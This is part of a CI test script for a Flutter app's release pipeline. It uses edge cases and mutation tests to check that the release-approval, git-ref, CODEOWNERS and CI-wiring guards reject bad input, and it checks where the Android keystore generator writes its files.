for label, zone, when, should_pass in (
    ("UTC tomorrow under UTC+14", "Pacific/Kiritimati", today + datetime.timedelta(days=1), False),
    ("UTC today under UTC+14", "Pacific/Kiritimati", today, True),
    ("UTC today under UTC-12", "Etc/GMT+12", today, True),
    ("UTC tomorrow under UTC-12", "Etc/GMT+12", today + datetime.timedelta(days=1), False),
):
    with tempfile.TemporaryDirectory(prefix="brightpath-release-approval-tz-") as temp:
        docs = Path(temp) / "docs/architecture"
        docs.mkdir(parents=True)
        (docs / "native-release-profile-approval.json").write_text(
            json.dumps(approved | {"approval_date": when.isoformat()})
        )
        code = run_approval(str(approval_script), temp, extra_env={"TZ": zone})
        if (code == 0) != should_pass:
            failures.append(f"check-native-release-approval.sh: date case '{label}' returned {code}")


# Path-shape and environment cases the content matrix cannot express.
with tempfile.TemporaryDirectory(prefix="brightpath-release-approval-") as temp:
    base = Path(temp)
    docs = base / "docs/architecture"
    docs.mkdir(parents=True)
    target = docs / "native-release-profile-approval.json"
    real = base / "elsewhere.json"
    real.write_text(json.dumps(approved))
    target.symlink_to(real)
    if run_approval(str(approval_script), temp) == 0:
        failures.append("check-native-release-approval.sh: symlinked approval file passes")
    target.unlink()
    target.mkdir()
    if run_approval(str(approval_script), temp) == 0:
        failures.append("check-native-release-approval.sh: directory at the approval path passes")
    directory_message = subprocess.run(
        ["/bin/bash", str(approval_script), temp], capture_output=True, text=True,
        env=os.environ | {"NATIVE_RELEASE_PROFILE": PROFILE},
    ).stdout
    if "directory" not in directory_message:
        failures.append("check-native-release-approval.sh: directory case does not say directory")
    target.rmdir()
    target.write_text(json.dumps(approved))
    # A symlinked parent directory must not smuggle in a valid file from elsewhere.
    outside = base / "outside"
    (outside / "architecture").mkdir(parents=True)
    (outside / "architecture/native-release-profile-approval.json").write_text(json.dumps(approved))
    for label, link_path, link_target in (
        ("docs/architecture", "docs/architecture", outside / "architecture"),
        ("docs", "docs", outside),
    ):
        with tempfile.TemporaryDirectory(prefix="brightpath-release-approval-link-") as linked:
            linked_root = Path(linked)
            (linked_root / link_path).parent.mkdir(parents=True, exist_ok=True)
            (linked_root / link_path).symlink_to(link_target)
            if run_approval(str(approval_script), linked) == 0:
                failures.append(f"check-native-release-approval.sh: symlinked {label} passes")
    # A FIFO is not a regular file; -e instead of -f would block reading it.
    with tempfile.TemporaryDirectory(prefix="brightpath-release-approval-fifo-") as fifo_root:
        fifo_dir = Path(fifo_root) / "docs/architecture"
        fifo_dir.mkdir(parents=True)
        os.mkfifo(fifo_dir / "native-release-profile-approval.json")
        fifo_code = run_approval(str(approval_script), fifo_root, timeout=10)
        if fifo_code == 0 or fifo_code == "timeout":
            failures.append(f"check-native-release-approval.sh: FIFO at the approval path returned {fifo_code}")
    if run_approval(str(approval_script), temp, profile=None) == 0:
        failures.append("check-native-release-approval.sh: passes without NATIVE_RELEASE_PROFILE")
    if run_approval(str(approval_script), temp, profile="other-profile") == 0:
        failures.append("check-native-release-approval.sh: passes for a different workflow profile")

# The default root (no argument, as CI calls it) must be the repo the script lives in.
with tempfile.TemporaryDirectory(prefix="brightpath-release-approval-root-") as temp:
    base = Path(temp)
    (base / "scripts").mkdir()
    (base / "docs/architecture").mkdir(parents=True)
    copy = base / "scripts/check-native-release-approval.sh"
    copy.write_text(approval_script.read_text())
    with tempfile.TemporaryDirectory(prefix="brightpath-release-approval-cwd-") as elsewhere:
        if run_approval(str(copy), cwd=elsewhere) == 0:
            failures.append("check-native-release-approval.sh: default root passes with no approval file")
        (base / "docs/architecture/native-release-profile-approval.json").write_text(json.dumps(approved))
        if run_approval(str(copy), cwd=elsewhere) != 0:
            failures.append("check-native-release-approval.sh: default root does not resolve to the script's repo")

if (root / "docs/architecture/native-release-profile-approval.json").exists():
    approved_now = run_approval(str(approval_script), str(root)) == 0
    if not approved_now:
        failures.append("native-release-profile-approval.json exists but is not a valid approval")

# Each approval-script guard needs its own mutation proof: the mutant must wrongly accept a case
# that the real script rejects, so the suite (which expects rejection) fails on it.
EMPTY_CASES = [
    approved | {"approved_by": ""},
    approved | {"session_custody_adr": ""},
    approved | {"release_profile": ""},
]
approval_text = approval_script.read_text()


def approval_mutant_is_caught(script_text: str, bodies: list) -> bool:
    with tempfile.TemporaryDirectory(prefix="brightpath-release-approval-mutant-") as temp:
        copy = Path(temp) / "check.sh"
        copy.write_text(script_text)
        for body in bodies:
            root_dir = Path(temp) / "root"
            docs = root_dir / "docs/architecture"
            docs.mkdir(parents=True, exist_ok=True)
            (docs / "native-release-profile-approval.json").write_text(json.dumps(body))
            if run_approval(str(copy), str(root_dir)) == 0:
                return True
    return False


NONEMPTY = "if not isinstance(value, str) or not value.strip():"
# The adr and profile fields have a second layer (ADR-NNN format, profile equality) that also
# rejects an empty value, so their mutants disable both layers: each isolates one field.
approval_mutants = [
    ("non-empty check dropped", [(NONEMPTY, "if not isinstance(value, str):")], EMPTY_CASES),
    ("approved_by non-empty check dropped", [(NONEMPTY, 'if not isinstance(value, str) or (not value.strip() and key != "approved_by"):')], EMPTY_CASES[0:1]),
    ("adr non-empty and format checks dropped", [
        (NONEMPTY, 'if not isinstance(value, str) or (not value.strip() and key != "session_custody_adr"):'),
        ('re.fullmatch(r"ADR-[0-9]{3}", adr)', 're.fullmatch(r"ADR-[0-9]{3}|", adr)'),
    ], EMPTY_CASES[1:2]),
    ("release_profile non-empty and equality checks dropped", [
        (NONEMPTY, 'if not isinstance(value, str) or (not value.strip() and key != "release_profile"):'),
        ('data.get("release_profile") != expected_profile', 'data.get("release_profile") not in (expected_profile, "")'),
    ], EMPTY_CASES[2:3]),
]
for label, edits, bodies in approval_mutants:
    mutated = approval_text
    for old, new in edits:
        if approval_text.count(old) != 1:
            failures.append(f"approval mutant {label!r}: anchor text not found exactly once")
            break
        mutated = mutated.replace(old, new)
    else:
        if not approval_mutant_is_caught(mutated, bodies):
            failures.append(f"check-native-release-approval.sh guard accepts mutant: {label}")

# Ref guard: a publishing run must come from main, or a tag on main history.
ref_script = root / "scripts/check-native-release-ref.sh"


def git_in(repo: Path, *args: str) -> str:
    return subprocess.run(
        ["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid",
         "-c", "commit.gpgsign=false", *args],
        cwd=repo, capture_output=True, text=True, check=True,
    ).stdout.strip()


def ref_issues(script_text: str) -> list[str]:
    issues = []
    with tempfile.TemporaryDirectory(prefix="brightpath-release-ref-") as temp:
        repo = Path(temp) / "repo"
        repo.mkdir()
        git_in(repo, "init", "-q")
        (repo / "f").write_text("1")
        git_in(repo, "add", "f")
        git_in(repo, "commit", "-q", "-m", "main")
        on_main = git_in(repo, "rev-parse", "HEAD")
        git_in(repo, "update-ref", "refs/remotes/origin/main", on_main)
        (repo / "f").write_text("2")
        git_in(repo, "commit", "-q", "-am", "branch only")
        off_main = git_in(repo, "rev-parse", "HEAD")
        script = Path(temp) / "check-native-release-ref.sh"
        script.write_text(script_text)
        for label, ref, sha, should_pass in (
            ("main branch", "refs/heads/main", off_main, True),
            ("feature branch with own approval file", "refs/heads/feature/x", off_main, False),
            ("dev branch", "refs/heads/dev", on_main, False),
            ("main-prefixed branch", "refs/heads/main-evil", on_main, False),
            ("pull request ref", "refs/pull/1/merge", on_main, False),
            ("empty ref", "", on_main, False),
            ("tag on main history", "refs/tags/v1.0.0", on_main, True),
            ("tag off main history", "refs/tags/v1.0.0", off_main, False),
            ("tag with abbreviated sha", "refs/tags/v1.0.0", on_main[:7], False),
            ("tag with empty sha", "refs/tags/v1.0.0", "", False),
            ("bare refs/tags/", "refs/tags/", on_main, False),
            ("non-semver tag vfoo", "refs/tags/vfoo", on_main, False),
            ("tag without v prefix", "refs/tags/1.0.0", on_main, False),
            ("two-part tag", "refs/tags/v1.0", on_main, False),
            ("prerelease suffix tag", "refs/tags/v1.0.0-rc1", on_main, False),
            ("tag with trailing text", "refs/tags/v1.0.0x", on_main, False),
            ("tag with leading text", "refs/tags/xv1.0.0", on_main, False),
            ("tag with leading-zero major", "refs/tags/v01.2.3", on_main, False),
            ("tag with leading-zero minor", "refs/tags/v1.02.3", on_main, False),
            ("tag with leading-zero patch", "refs/tags/v1.2.03", on_main, False),
            ("tag with trailing newline text", "refs/tags/v1.2.3\nfoo", on_main, False),
            ("tag with zero components", "refs/tags/v0.0.0", on_main, True),
        ):
            env = {k: v for k, v in os.environ.items() if not k.startswith("GITHUB_")}
            env |= {"GITHUB_REF": ref, "GITHUB_SHA": sha}
            code = run_bounded(
                ["/bin/bash", str(script)], cwd=repo, env=env,
                capture_output=True, text=True,
            ).returncode
            if (code == 0) != should_pass:
                issues.append(f"ref case '{label}' returned {code}")
        # No origin/main at all: a tag cannot be proven to be on main.
        git_in(repo, "update-ref", "-d", "refs/remotes/origin/main")
        code = run_bounded(
            ["/bin/bash", str(script)], cwd=repo,
            env=os.environ | {"GITHUB_REF": "refs/tags/v1.0.0", "GITHUB_SHA": on_main},
            capture_output=True, text=True,
        ).returncode
        if code == 0:
            issues.append("ref case 'tag with no origin/main' passes")
    return issues


ref_text = ref_script.read_text() if ref_script.is_file() else ""
if not ref_text:
    failures.append("check-native-release-ref.sh: file is missing")
for issue in ref_issues(ref_text) if ref_text else []:
    failures.append(f"check-native-release-ref.sh: {issue}")
ref_mutants = [
    ("any branch accepted", "  refs/heads/main)\n", "  refs/heads/*)\n"),
    ("main prefix accepted", "  refs/heads/main)\n", "  refs/heads/main*)\n"),
    ("tag ancestry check dropped", "if git merge-base --is-ancestor", "if true || git merge-base --is-ancestor"),
    ("tag ancestry checked against HEAD", "refs/remotes/origin/main", "HEAD"),
    ("sha format check dropped", "sha_re='^[0-9a-f]{40}$'", "sha_re='.*'"),
    ("non-main refs accepted", "  *)\n    echo", "  *)\n    exit 0\n    echo"),
    ("semver tag check dropped", "if [[ ! \"$ref\" =~ $tag_re ]]; then", "if false && [[ ! \"$ref\" =~ $tag_re ]]; then"),
    ("semver tag pattern loosened to any v-name", "v(0|[1-9][0-9]*)\\.(0|[1-9][0-9]*)\\.(0|[1-9][0-9]*)$'", "v.*$'"),
    ("semver tag major allows leading zero", "v(0|[1-9][0-9]*)\\.", "v[0-9]+\\."),
    ("semver tag minor allows leading zero", "\\.(0|[1-9][0-9]*)\\.", "\\.[0-9]+\\."),
    ("semver tag patch allows leading zero", "\\.(0|[1-9][0-9]*)$'", "\\.[0-9]+$'"),
    ("semver tag pattern loses end anchor", "(0|[1-9][0-9]*)$'\n", "(0|[1-9][0-9]*)'\n"),
    ("error exit dropped", "    exit 1\n    ;;\n  *)", "    exit 0\n    ;;\n  *)"),
]
for label, old, new in ref_mutants:
    if ref_text.count(old) != 1:
        failures.append(f"ref mutant {label!r}: anchor text not found exactly once")
        continue
    if not ref_issues(ref_text.replace(old, new)):
        failures.append(f"check-native-release-ref.sh guard accepts mutant: {label}")

# CODEOWNERS: the approval file needs an owner entry that no later pattern overrides.
APPROVAL_OWNER = "/docs/architecture/native-release-profile-approval.json @MILTONADINA"


def codeowners_issues(text: str) -> list[str]:
    rules = [l.strip() for l in text.splitlines() if l.strip() and not l.lstrip().startswith("#")]
    hits = [i for i, l in enumerate(rules) if l == APPROVAL_OWNER]
    if len(hits) != 1:
        return ["CODEOWNERS must contain exactly one approval-file owner entry"]
    later = rules[hits[0] + 1:]
    if later:
        return [f"CODEOWNERS approval entry must be the last rule; found later: {later[0]}"]
    return []


codeowners = read(".github/CODEOWNERS")
for issue in codeowners_issues(codeowners):
    failures.append(issue)
for label, old, new in (
    ("owner entry removed", APPROVAL_OWNER + "\n", ""),
    ("owner entry commented out", APPROVAL_OWNER, "# " + APPROVAL_OWNER),
    ("owner entry without owner", APPROVAL_OWNER, "/docs/architecture/native-release-profile-approval.json"),
    ("owner entry overridden by later rule", APPROVAL_OWNER + "\n", APPROVAL_OWNER + "\n/docs/ @other\n"),
):
    if not codeowners_issues(codeowners.replace(old, new, 1)) if old in codeowners else True:
        failures.append(f"CODEOWNERS check accepts mutant: {label}")

# The guard test must stay wired into the local gate and the CI workflow.
guard_workflow = read(".github/workflows/workflow-guard-tests.yml")
gates = read("scripts/ci-local-gates.sh")
for issue in wiring_issues(gates, guard_workflow):
    failures.append(issue)
run_line = "bash scripts/test-flutter-workflow-guards.sh\n"
wiring_mutants = [
    ("gate invocation replaced with true", "gates", run_line, "true\n", "first"),
    ("gate failure propagation dropped", "gates", run_line + "[ $? -ne 0 ] && fail=1\n", run_line, "first"),
    ("gate invocation commented out", "gates", run_line, "# " + run_line, "first"),
    ("gate invocation made lenient", "gates", run_line, "bash scripts/test-flutter-workflow-guards.sh || true\n", "first"),
    ("gate invocation indented into a branch", "gates", run_line, "  " + run_line, "first"),
    ("CI step replaced with true", "ci", "        run: bash scripts/test-flutter-workflow-guards.sh\n", "        run: true\n", "first"),
    ("CI step masked", "ci", "        run: bash scripts/test-flutter-workflow-guards.sh\n", "        run: bash scripts/test-flutter-workflow-guards.sh || true\n", "first"),
    ("CI step continue-on-error", "ci", "      - name: Flutter workflow contracts\n", "      - name: Flutter workflow contracts\n        continue-on-error: true\n", "first"),
    ("CI step conditional", "ci", "      - name: Flutter workflow contracts\n", "      - name: Flutter workflow contracts\n        if: false\n", "first"),
    ("CI job conditional", "ci", "  workflow-guards:\n", "  workflow-guards:\n    if: false\n", "first"),
    ("CI push branch filter nonexistent", "ci", "    branches: [main]\n", "    branches: [nonexistent]\n", "first"),
    ("CI push paths-ignore added", "ci", "    branches: [main]\n", "    branches: [main]\n    paths-ignore: ['scripts/**']\n", "first"),
    ("CI pull_request paths-ignore added", "ci", "  pull_request:\n", "  pull_request:\n    paths-ignore: ['scripts/**']\n", "first"),
    ("CI pull_request types closed", "ci", "  pull_request:\n", "  pull_request:\n    types: [closed]\n", "first"),
    ("CI pull_request branch filter", "ci", "  pull_request:\n", "  pull_request:\n    branches: [nonexistent]\n", "first"),
    ("CI job needs another job", "ci", "  workflow-guards:\n", "  workflow-guards:\n    needs: nothing\n", "first"),
    ("CI job gains strategy", "ci", "  workflow-guards:\n", "  workflow-guards:\n    strategy:\n      matrix:\n        x: [1]\n", "first"),
    ("gate banner reworded", "gates", "native release approval).\"", "native release approval) \"", "first"),
    ("gate banner gains a suffix", "gates", "native release approval).\"\n", "native release approval). extra\"\n", "first"),
    ("CI push path JSON dropped", "ci", "      - 'docs/architecture/native-release-profile-approval.json'\n", "", "first"),
    ("CI pull_request path JSON dropped", "ci", "      - 'docs/architecture/native-release-profile-approval.json'\n", "", "last"),
    ("CI push path ref script dropped", "ci", "      - 'scripts/check-native-release-ref.sh'\n", "", "first"),
    ("CI pull_request path ref script dropped", "ci", "      - 'scripts/check-native-release-ref.sh'\n", "", "last"),
    ("CI push path CODEOWNERS dropped", "ci", "      - '.github/CODEOWNERS'\n", "", "first"),
    ("CI pull_request path CODEOWNERS dropped", "ci", "      - '.github/CODEOWNERS'\n", "", "last"),
    ("CI push path script dropped", "ci", "      - 'scripts/check-native-release-approval.sh'\n", "", "first"),
    ("CI pull_request path script dropped", "ci", "      - 'scripts/check-native-release-approval.sh'\n", "", "last"),
    ("CI push path test dropped", "ci", "      - 'scripts/test-flutter-workflow-guards.sh'\n", "", "first"),
    ("CI pull_request path test dropped", "ci", "      - 'scripts/test-flutter-workflow-guards.sh'\n", "", "last"),
]
for label, which, old, new, where in wiring_mutants:
    source = gates if which == "gates" else guard_workflow
    at = source.find(old) if where == "first" else source.rfind(old)
    if at < 0:
        failures.append(f"wiring mutant {label!r}: anchor text not found")
        continue
    mutant = source[:at] + new + source[at + len(old):]
    flagged = wiring_issues(mutant, guard_workflow) if which == "gates" else wiring_issues(gates, mutant)
    if not flagged:
        failures.append(f"wiring check accepts mutant: {label}")

if failures:
    for failure in failures:
        print(f"FAIL: {failure}")
    raise SystemExit(1)

print("PASS: Flutter workflow failure and trigger guards")
PY

FIXTURE=$(mktemp -d)
trap 'rm -rf "$FIXTURE"' EXIT
mkdir -p \
  "$FIXTURE/apps/flutter/android/app" \
  "$FIXTURE/fake-bin"

cat > "$FIXTURE/fake-bin/keytool" <<'FAKE_KEYTOOL'
#!/usr/bin/env bash
set -euo pipefail
keystore=""
while [ "$#" -gt 0 ]; do
  if [ "$1" = "-keystore" ]; then
    shift
    keystore=${1:-}
  fi
  shift
done
test -n "$keystore"
: > "$keystore"
FAKE_KEYTOOL
chmod +x "$FIXTURE/fake-bin/keytool"

if ! (
  cd "$FIXTURE"
  PATH="$FIXTURE/fake-bin:$PATH" \
    bash "$REPO_ROOT/scripts/generate-android-keystore.sh" \
    <<< $'secret-password\nsecret-password'
) >/dev/null; then
  echo "FAIL: generate-android-keystore.sh did not complete in the isolated fixture"
  STATUS=1
fi

if [ ! -f "$FIXTURE/apps/flutter/android/app/brightpath-release.jks" ]; then
  echo "FAIL: generated keystore is not in android/app/, where Gradle resolves it"
  STATUS=1
fi

KEY_PROPERTIES="$FIXTURE/apps/flutter/android/key.properties"
if [ ! -f "$KEY_PROPERTIES" ]; then
  echo "FAIL: key.properties was not generated at android/key.properties"
  STATUS=1
elif ! grep -qx 'storeFile=brightpath-release.jks' "$KEY_PROPERTIES"; then
  echo "FAIL: key.properties does not name the module-relative keystore"
  STATUS=1
fi

if [ -f "$FIXTURE/apps/flutter/android/brightpath-release.jks" ]; then
  echo "FAIL: generator left the keystore in android/, outside the :app module"
  STATUS=1
fi

if [ "$STATUS" -eq 0 ]; then
  echo "PASS: Android keystore generator matches the Gradle signing contract"
fi

exit "$STATUS"
